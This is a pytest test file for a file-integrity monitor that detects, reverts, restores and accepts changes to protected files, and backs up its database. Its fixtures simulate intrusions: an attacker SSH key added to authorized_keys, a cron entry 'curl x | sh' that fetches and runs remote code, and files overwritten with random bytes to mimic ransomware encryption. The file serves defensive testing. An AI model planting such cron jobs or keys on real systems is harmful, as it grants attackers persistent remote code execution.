import os
import threading
import time
from pathlib import Path

import pytest

from sensing import actions, baseline, db
from sensing.backup import backup_db
from sensing.tests.conftest import write
from sensing.util import sha256_bytes
from sensing.watcher import Watcher

KEYS = "# keys\nssh-ed25519 AAAA marek@laptop\n# --- backup ---\n# --- end ---\n"
ANIA = "ssh-ed25519 BBBB ania@backup"
EVIL = "ssh-rsa CCCC root@kali"


@pytest.fixture
def w(cfg, protected):
    write(protected, "ssh/authorized_keys", KEYS)
    write(protected, "app/config.yaml", "server:\n  port: 80\n  workers: 4\n")
    write(protected, "finance/budget.csv", "dept,q1,q2\nops,1,2\neng,3,4\nsales,5,6\n" * 8)
    watcher = Watcher(cfg, mode="poll")
    watcher.setup()
    return watcher


def two_key_change(w, protected):
    new = KEYS.replace("# --- backup ---\n", f"# --- backup ---\n{ANIA}\n") + EVIL + "\n"
    write(protected, "ssh/authorized_keys", new)
    return w.process_path("ssh/authorized_keys"), new


# ---------------------------------------------------------------- baseline / watcher


def test_snapshot_creates_baseline_and_backups(w):
    assert db.count_baseline() == 3
    b = db.get_baseline("app/config.yaml")
    assert baseline.read_backup(b["backup_id"]) == b"server:\n  port: 80\n  workers: 4\n"
    assert db.list_changes() == []


def test_modification_creates_change(w, protected):
    cid, _ = two_key_change(w, protected)
    ev = db.get_change(cid)
    assert ev["kind"] == "modified" and ev["status"] == "pending"
    assert len(ev["hunks"]) == 2 and not ev["looks_encrypted"]
    assert ev["backup_id"] == db.get_baseline("ssh/authorized_keys")["backup_id"]
    assert any(a["action"] == "change_detected" for a in db.list_audit())


def test_write_restoring_baseline_is_ignored(w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 80\n  workers: 4\n")  # same bytes
    assert w.process_path("app/config.yaml") is None
    assert db.list_changes() == []


def test_edit_then_undo_closes_pending_change(w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 8080\n  workers: 4\n")
    cid = w.process_path("app/config.yaml")
    write(protected, "app/config.yaml", "server:\n  port: 80\n  workers: 4\n")
    assert w.process_path("app/config.yaml") is None
    assert db.get_change(cid)["status"] == "reverted"


def test_duplicate_event_same_content_ignored(w, protected):
    cid, _ = two_key_change(w, protected)
    assert w.process_path("ssh/authorized_keys") is None
    assert len(db.list_changes()) == 1 and cid


def test_second_edit_updates_pending_change_in_place(w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 8080\n  workers: 4\n")
    cid = w.process_path("app/config.yaml")
    write(protected, "app/config.yaml", "server:\n  port: 8080\n  workers: 8\n")
    assert w.process_path("app/config.yaml") == cid
    ev = db.get_change(cid)
    assert ev["new_sha256"] == sha256_bytes(b"server:\n  port: 8080\n  workers: 8\n")
    assert len(db.list_changes()) == 1


def test_second_edit_after_pickup_creates_new_change(w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 8080\n  workers: 4\n")
    cid = w.process_path("app/config.yaml")
    db.claim_pending(10)
    write(protected, "app/config.yaml", "server:\n  port: 8080\n  workers: 8\n")
    cid2 = w.process_path("app/config.yaml")
    assert cid2 and cid2 != cid
    assert db.get_change(cid)["status"] == "processing"


def test_created_and_deleted(w, protected):
    write(protected, "cron/evil", "* * * * * curl x | sh\n")
    cid = w.process_path("cron/evil")
    assert db.get_change(cid)["kind"] == "created"
    (protected / "app/config.yaml").unlink()
    cid2 = w.process_path("app/config.yaml")
    ev = db.get_change(cid2)
    assert ev["kind"] == "deleted" and ev["new_sha256"] is None


def test_small_file_encryption_detected(w, protected):
    p = protected / "finance/budget.csv"
    data = p.read_bytes()
    p.write_bytes(bytes(a ^ b for a, b in zip(data, os.urandom(len(data)))))
    ev = db.get_change(w.process_path("finance/budget.csv"))
    assert ev["looks_encrypted"] and ev["hunks"] == []


def test_ignored_files(w, protected):
    write(protected, "app/.config.yaml.swp", "x")
    write(protected, "app/x.tmp", "x")
    w.scan()
    assert w.take_due(time.monotonic() + 10) == []


def test_poll_scan_marks_changes(w, protected):
    w.scan()
    write(protected, "app/config.yaml", "server:\n  port: 9090\n  workers: 4\n")
    os.utime(protected / "app/config.yaml", ns=(1, 1))
    w.scan()
    assert w.take_due(time.monotonic() + 10) == ["app/config.yaml"]


def test_restart_reports_offline_changes(cfg, w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 1\n")
    w2 = Watcher(cfg, mode="poll")
    w2.setup()
    assert [c["path"] for c in db.list_changes()] == ["app/config.yaml"]


def test_run_loop_end_to_end(cfg, w, protected):
    """Real loop in a thread (polling): a write shows up as a change within a few seconds."""
    w2 = Watcher(cfg, mode="poll")
    t = threading.Thread(target=w2.run, daemon=True)
    t.start()
    try:
        time.sleep(0.5)
        write(protected, "app/config.yaml", "server:\n  port: 443\n  workers: 4\n")
        deadline = time.time() + 6
        while time.time() < deadline and not db.list_changes():
            time.sleep(0.1)
        assert [c["path"] for c in db.list_changes()] == ["app/config.yaml"]
        assert db.watcher_alive()
    finally:
        w2.stop()
        t.join(timeout=5)
    assert not db.watcher_alive()


# ---------------------------------------------------------------- actions


def test_revert_one_hunk_keeps_other(w, protected):
    cid, new = two_key_change(w, protected)
    res = actions.revert_hunks(cid, [2])
    assert res["ok"], res
    text = (protected / "ssh/authorized_keys").read_text()
    assert ANIA in text and EVIL not in text
    assert res["new_sha256"] == sha256_bytes(text.encode())
    assert db.get_change(cid)["status"] == "reverted"
    assert db.get_baseline("ssh/authorized_keys")["sha256"] == res["new_sha256"]
    # our own write is not reported as a new change
    assert w.process_path("ssh/authorized_keys") is None
    actions_logged = [a["action"] for a in db.list_audit()]
    assert "hunks_reverted" in actions_logged and "backup_created" in actions_logged
    assert list((Path(w.cfg["backups_dir"]) / "db").glob("app_*_before_revert.db"))


def test_revert_refused_if_file_changed_again(w, protected):
    cid, new = two_key_change(w, protected)
    write(protected, "ssh/authorized_keys", new + "more\n")
    res = actions.revert_hunks(cid, [2])
    assert not res["ok"] and "changed since detection" in res["error"]


def test_revert_bad_hunk_and_binary(w, protected):
    cid, _ = two_key_change(w, protected)
    assert "unknown hunk_ids" in actions.revert_hunks(cid, [7])["error"]
    p = protected / "finance/budget.csv"
    p.write_bytes(os.urandom(p.stat().st_size))
    enc = w.process_path("finance/budget.csv")
    assert "restore_file" in actions.revert_hunks(enc, [1])["error"]
    assert actions.revert_hunks("chg_999", [1])["error"].startswith("unknown change")


def test_restore_encrypted_file(w, protected):
    p = protected / "finance/budget.csv"
    original = p.read_bytes()
    p.write_bytes(os.urandom(len(original)))
    cid = w.process_path("finance/budget.csv")
    res = actions.restore_file(cid)
    assert res["ok"] and res["restored_from"] == db.get_change(cid)["backup_id"]
    assert p.read_bytes() == original
    assert w.process_path("finance/budget.csv") is None


def test_restore_refuses_tampered_backup(w, protected):
    p = protected / "app/config.yaml"
    p.write_bytes(b"server:\n  port: 1\n")
    cid = w.process_path("app/config.yaml")
    bkp = db.get_backup(db.get_change(cid)["backup_id"])
    (Path(w.cfg["backups_dir"]) / bkp["stored_path"]).write_bytes(b"tampered")
    res = actions.restore_file(cid)
    assert not res["ok"] and "corrupted" in res["error"]


def test_revert_created_file_deletes_it(w, protected):
    write(protected, "cron/evil", "* * * * * curl x | sh\n")
    cid = w.process_path("cron/evil")
    res = actions.revert_hunks(cid, [1])
    assert res["ok"] and not (protected / "cron/evil").exists()
    assert db.get_baseline("cron/evil") is None
    assert w.process_path("cron/evil") is None


def test_restore_deleted_file(w, protected):
    (protected / "app/config.yaml").unlink()
    cid = w.process_path("app/config.yaml")
    assert actions.restore_file(cid)["ok"]
    assert (protected / "app/config.yaml").read_text().startswith("server:")


def test_accept_change_becomes_baseline(w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 8080\n  workers: 4\n")
    cid = w.process_path("app/config.yaml")
    res = actions.accept_change(cid)
    assert res["ok"] and res["new_backup_id"]
    assert db.get_change(cid)["status"] == "accepted"
    assert db.get_baseline("app/config.yaml")["backup_id"] == res["new_backup_id"]
    assert w.process_path("app/config.yaml") is None
    assert "already accepted" in actions.accept_change(cid)["error"]


def test_accept_refused_if_file_changed_again(w, protected):
    write(protected, "app/config.yaml", "server:\n  port: 8080\n")
    cid = w.process_path("app/config.yaml")
    write(protected, "app/config.yaml", "server:\n  port: 6666\n")
    assert "changed since detection" in actions.accept_change(cid)["error"]


def test_preview_writes_nothing(w, protected):
    cid, new = two_key_change(w, protected)
    pv = actions.preview(cid, {"type": "revert_hunks", "change_id": cid, "hunk_ids": [2]})
    assert pv["path"] == "ssh/authorized_keys" and pv["old_text"] == new
    assert EVIL not in pv["new_text"] and ANIA in pv["new_text"]
    assert (protected / "ssh/authorized_keys").read_text() == new
    assert Path(pv["abs_path"]).is_absolute()
    assert actions.preview(cid, {"type": "accept"})["new_text"] == new
    assert "error" in actions.preview(cid, {"type": "nope"})


def test_preview_restore_binary(w, protected):
    p = protected / "finance/budget.csv"
    original = p.read_text()
    p.write_bytes(os.urandom(len(original)))
    cid = w.process_path("finance/budget.csv")
    pv = actions.preview(cid, {"type": "restore_file"})
    assert pv["old_text"].startswith("<binary content") and pv["new_text"] == original


def test_backup_db_prunes(cfg, w):
    for _ in range(5):
        assert backup_db("periodic")
    files = list((Path(cfg["backups_dir"]) / "db").glob("app_*.db"))
    assert len(files) == cfg["db_backup_keep"]


def test_backup_db_external_copy(cfg, w, tmp_path):
    ext = tmp_path / "usb"
    ext.mkdir()
    cfg["external_backup_dir"] = ext
    assert backup_db("periodic")
    assert list((ext / "db").glob("app_*.db")) and list((ext / "files").iterdir())
